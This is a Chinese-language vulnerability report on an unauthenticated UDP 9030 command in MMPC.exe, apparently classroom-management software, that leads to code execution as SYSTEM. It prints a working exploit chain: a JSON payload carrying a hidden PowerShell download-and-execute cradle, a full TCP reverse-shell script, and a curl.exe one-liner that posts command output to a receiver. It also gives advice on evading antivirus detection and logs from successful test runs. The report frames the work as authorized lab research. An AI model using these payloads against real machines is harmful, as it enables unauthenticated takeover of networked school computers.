# 9030 命令执行链路分析

> **授权边界**：本文与配套工具仅用于本项目自有样本、本地实验室与 GitHub Actions 独立 runner 上的验证，
> 不对任何未授权主机执行。文中命令均可在自有环境复现。

**目标**：验证一个设想 —— 能否在 UDP 9030 的单条 JSON 命令里“嵌套一个完整脚本”，
让被控端落盘新脚本并执行，进而由被控端主动建立一条新的 TCP 连接，从而获得 SYSTEM 权限的交互式控制。

**结论：可行，已在 GitHub Actions `windows-latest` 上实跑 PASS。**
`{"type":"killallproc","cmd3":"<一行 powershell 下载器>"}` → `<安装目录>\kill3.bat` →
`CreateProcessW(NULL, L"<安装目录>\kill3.bat")`（SYSTEM/Session 0）→ PowerShell 下载并执行 `rev_shell.ps1` →
反向 TCP 连回攻击者，`whoami` = **`nt authority\system`**，可交互执行任意命令。

---

## §0 结论速览

| # | 结论 | 依据 |
|---|------|------|
| 1 | `killallproc.cmd3` 被**逐字节**写入 `<安装目录>\kill3.bat`，内容不做任何转义/包装 | `MMPC!FUN_0043a010` 伪码：`ofstream << stack_cmd3` |
| 2 | 执行方式是 `CreateProcessW(NULL, L"<安装目录>\kill3.bat", …)`，**没有** `cmd.exe /c` 字符串 | `FUN_0043b8b0` 伪码；`search_strings("cmd")` 全库仅 `.CMD`/`.cmd` 两个无关串 |
| 3 | 该进程继承 MMPC 服务身份：**SYSTEM、Session 0**（实测 `SeDebugPrivilege Enabled`） | Actions run `42661869182` `results.json` |
| 4 | UDP JSON 上限 1023 B ⇒ 脚本不宜内联，改用**一行下载器 + HTTP 二次下载**；实测载荷 206 B | `results.json.json_payload_bytes=206` |
| 5 | 回连成功且为**双向交互**（不止 banner）：下发 `whoami / hostname / whoami /priv / 写 marker / 读 marker` 均有回显 | `results.json.lines` |
| 6 | `kill3.bat` 快照与发送的 `cmd3` **完全一致**；`C:\oe_rce_marker.txt` 落盘 | `kill3.bat.snapshot`、`marker.txt` |
| 7 | 因此“9030 只极少数命令回包”不再构成限制：**一条无回包命令即可换取一条持久双向 TCP 通道** | run `42661869182` |

---

## §1 静态机制链（REA 证据）

样本：`MMPC.exe`，PE32 x86，SHA-256 `2588ef277a114f035e09d415d95ca8dd2038b8014696e82a2577cf0e7ee5437d`。

```
UDP 9030  {"type":"killallproc","cmd1":...,"cmd3":...}
   └─ 分派器 → FUN_0043a010
        ├─ FUN_00415720("%s\n%s\n")                       // 仅日志模板
        ├─ FUN_00404410(&s)                               // 空 std::string
        ├─ FUN_00415050(&path, "kill3.bat")               // <exe目录>\kill3.bat（全路径）
        ├─ FUN_00404960 / FUN_00434280  →  std::ofstream(path)
        ├─ operator<< ( stack_cmd3 )                      // cmd3 原样写入
        ├─ FUN_0043e830                                   // close
        └─ FUN_0043b8b0( L"<exe目录>\kill3.bat" )
              └─ CreateProcessW(NULL, batPath, NULL, NULL, FALSE, 0,
                                NULL, NULL, &si, &pi)     // 失败日志 "RUN error %s"
        （FUN_00439ef0()==0 时：另写 kill1.bat 并执行 cmd1 —— 仅老系统路径）
```

关键证据（REA Evidence）：

| 事实 | Evidence |
|------|----------|
| `FUN_0043a010` 伪码（写 bat → 执行） | `ev_fa0fc3f8…`（parent `ev_9615f2fe…`） |
| 该函数仅引用 5 个字符串：`"%s\n%s\n"`、`kill3.bat`、`kill1.bat`（无 cmd.exe） | `ev_5ff076b9…` |
| `FUN_0043b8b0` = `CreateProcessW(NULL, path, …)` | `ev_c2d93cb1…` |
| `FUN_00415050` = `GetModuleFileNameA` + 截断到最后一个 `\` + 追加文件名 | `ev_9d993a43…` |
| 全库 `cmd` 只命中 `.CMD`/`.cmd`（另一函数） | `ev_21e9709d…`、`ev_e4d8abf1…` |

> 说明：`CreateProcessW` 对 `.bat` 的隐式执行由 Windows 自行转交批处理解释器，
> 因此“静态没有 cmd.exe 字符串”与“实际能执行 bat”并不矛盾；实机 marker 已证明其确实执行。

---

## §2 载荷设计（1023 B 约束下）

线上 JSON 必须 ≤1023 B。`cmd3` 采用**一行下载器**，脚本本体走 HTTP：

```json
{"type":"killallproc","cmd1":"","cmd3":"powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command \"IEX((New-Object Net.WebClient).DownloadString('http://127.0.0.1:8080/rev_shell.ps1'))\""}
```

- 紧凑 JSON（`separators=(",",":")`）实测 **206 B**，余量充足。
- 批处理内**没有引号转义问题**：JSON 里的 `\"` 解码后就是 `"`，写入 bat 后仍可被 cmd 正确解析（已由实跑验证）。
- 下载地址可用 `127.0.0.1`、攻击者 IP、UNC 路径或 `bitsadmin`/`certutil` 等替代；
  若目标不能出网，可改为内联极短 PowerShell（约 300–600 B），仍可能落在 1023 B 内。

反向 shell 脚本（`rev_shell.ps1`，工具体内嵌）：

```powershell
$client = New-Object Net.Sockets.TcpClient
$client.Connect('127.0.0.1', 4444)
$stream = $client.GetStream(); $writer = New-Object IO.StreamWriter($stream)
$reader = New-Object IO.StreamReader($stream); $writer.AutoFlush = $true
$writer.WriteLine('HELLO ' + (whoami))
while (($line = $reader.ReadLine()) -ne $null) {
    if ($line -eq 'EXIT') { break }
    $out = ''
    try { $out = (Invoke-Expression $line 2>&1 | Out-String) } catch { $out = $_.Exception.Message }
    $out = $out -replace "`r?`n", ' | '
    $writer.WriteLine('OUT ' + $out)
}
$client.Close()
```

---

## §3 工具与验证入口

投放通道与目标端 Agent 的当前实现见 [远程 Agent 实现](../../../development/tools/remote-agent.md)，9030 报文构造与发送见 [9030 命令页实现](../../../development/tools/mmpc9030.md)。自动化测试入口为 `tests/cases/agent.py`、`tests/cases/agent_deploy.py` 与 `python3 -m oseasy_toolkit mmpc-regress`。

## §4 实机结果（run `42661869182`）

运行：<https://github.com/NYSkyfox/Os-Easy/actions/runs/42661869182>（`windows-latest`，job success）
Artifact：`rce9030_output`（artifact id `13694946708`）

```json
{
  "mmpc_udp_listening": true,
  "banner": "non-vdi",
  "json_payload_bytes": 206,
  "connected": true,
  "peer": ["127.0.0.1", 56925],
  "greeting": "HELLO nt authority\\system",
  "system": true,
  "lines": [
    "GREETING HELLO nt authority\\system",
    "CMD whoami",
    "RESP OUT nt authority\\system | ",
    "CMD hostname",
    "RESP OUT runnervmm7ud1 | ",
    "CMD whoami /priv | findstr /i SeDebugPrivilege",
    "RESP OUT SeDebugPrivilege  Debug programs  Enabled  | ",
    "CMD echo RCE-MARKER-1794244267 > C:\\oe_rce_marker.txt",
    "RESP OUT ",
    "CMD type C:\\oe_rce_marker.txt",
    "RESP OUT RCE-MARKER-1794244267 | "
  ],
  "kill3_bat_matches": true,
  "verdict": "PASS"
}
```

`kill3.bat`（服务目录快照）与发送的 `cmd3` 逐字节一致；`C:\oe_rce_marker.txt` 存在。
`demo_exit.txt` = `EXITCODE=0`。

---

## §5 现实约束与风险

| 维度 | 说明 |
|------|------|
| 网络可达性 | UDP 9030 绑定 `[::]` 通配，**同网段可直接打**（前序 run `42443034555` 已从 LAN 侧实测成功）；跨网段需路由/防火墙放行（真实机房入站 UDP 9030 是否放行未验证） |
| 权限 | MMPC 为 SYSTEM/Session 0 ⇒ 落盘 bat 与子进程均为 SYSTEM；实测 `SeDebugPrivilege Enabled` |
| 回包 | `killallproc` 本身不回包，但反向 TCP 通道完全绕开该限制；只需一次单向投递 |
| 脚本约束 | JSON ≤1023 B；反引号/引号/换行在批处理中的解析差异已被实测覆盖（单行下载器可行） |
| 防御/AV | 依赖 PowerShell 下载执行，可能被 AMSI/EDR 拦（本次 runner 未拦）。单条命令加 `curl.exe` 回传的载荷见 [9030 命令页实现](../../../development/tools/mmpc9030.md)；9003 零文件方案见 [远程 Agent 与命令通道](../../../development/tools/remote-agent.md)（需占据教师 IP，未采用） |
| 副作用 | 会留下 `<exe目录>\kill3.bat`、marker/回连进程；另 `cmd1` 在 Win7/8 会生成 `kill1.bat` |
| 恢复 | 停/删 `OE_MMPC` 服务、删 `kill3.bat`/`kill1.bat`/marker、结束残留进程；本工作流已自动清理 |

### 5.1 杀软误报与单命令降噪（首选：9030 单命令）

投递链里真正容易触发告警的不是 9030 本身，而是 `cmd3` 的内容：**写 .bat + PowerShell `-ExecutionPolicy Bypass` + `IEX(DownloadString(...))`**。这套组合同时命中“脚本下载执行”“绕过执行策略”“命令行写入磁盘”三类规则，终端安全产品通常直接拦截或隔离。

在不改通道、不改权限的前提下，把 `cmd3` 从“下载器脚本”降为**一条 cmd.exe 命令 + 系统自带 `curl.exe` 回传**即可去掉脚本解释器与远程下载特征：

```bat
<命令> 2>&1 | curl.exe -s --max-time 20 -X POST --data-binary @- "http://<接收端>:<端口>/out?t=<tag>" & exit
```

- 载荷仍是 `{"type":"killallproc","cmd1":"","cmd3":"<单行命令>"}`，示例 209 B（上限 1023 B）；
- 不起 `powershell.exe`、无 `-ExecutionPolicy Bypass`、不下载任何脚本；`kill3.bat` 仍由 MMPC 自身落盘（协议固有，两种方案都有）；
- 代价：每次只执行一条命令、无持久交互；需要长期控制时再用本报告的 Agent 方案。

独立验证 run `43450089016` **PASS**（回传 `OE-SINGLE-CMD-OK` + `nt authority\system`，`kill3.bat` 与命令一致）。当前工具箱的 9030 命令页提供 `killallproc` 的报文构造与发送，持久通道使用远程控制页 Agent；实现见 [9030 命令页实现](../../../development/tools/mmpc9030.md)、[远程 Agent 实现](../../../development/tools/remote-agent.md)。

> 另一条零文件路径是 9003 `cmd 0x0D`，见 [远程 Agent 与命令通道](../../../development/tools/remote-agent.md)；它要求先占据学生配置的教师 IP（ARP/别名/改配置），9003 方案仅作协议研究记录。


---

## §6 对既有报告的影响

- `reports/mmpc/01_FULL_REVERSE.md` §6.2：原先只写“写 bat 后执行”，现补充**执行方式（CreateProcessW 全路径、SYSTEM）**与“单行脚本 → 新连接”的可利用形态。
- `reports/99_CONCLUSION.md`：安全表把 9030 RCE 的风险描述从“写 bat 执行”升级为“**一条命令换取 SYSTEM 双向 TCP 通道**（实测）”，新增台账 #28。
- 该能力不改变“9030 无认证、无来源校验”的既有结论，但显著降低利用门槛：无需回包、无需交互式 shell 前端。
- 单命令降噪模式以 `cmd3` = 一条 cmd.exe 命令 + `curl.exe` 回传完成验证；当前 9030 命令页与远程 Agent 的分工见 [9030 命令页实现](../../../development/tools/mmpc9030.md)、[远程 Agent 实现](../../../development/tools/remote-agent.md)。

---

- **可操作化**：当前工具箱的远程控制页实现 Agent 投放、多目标、文件、终端与截图；实现见 [远程 Agent 实现](../../../development/tools/remote-agent.md)。

## §7 残余未知

1. 真实机房入站 UDP 9030 是否放行、跨 VLAN 是否可达（未测，需现场）。
2. 正向/反向代理、终端 EDR 的拦截率（未测）。
3. 由 `cmd3` 拉起的长驻进程在用户注销/服务重启后的存活与清理策略（未测）。
4. 32 位/64 位 MMPC 的差异（本样本为 x86；x64 包内是否同源未核）。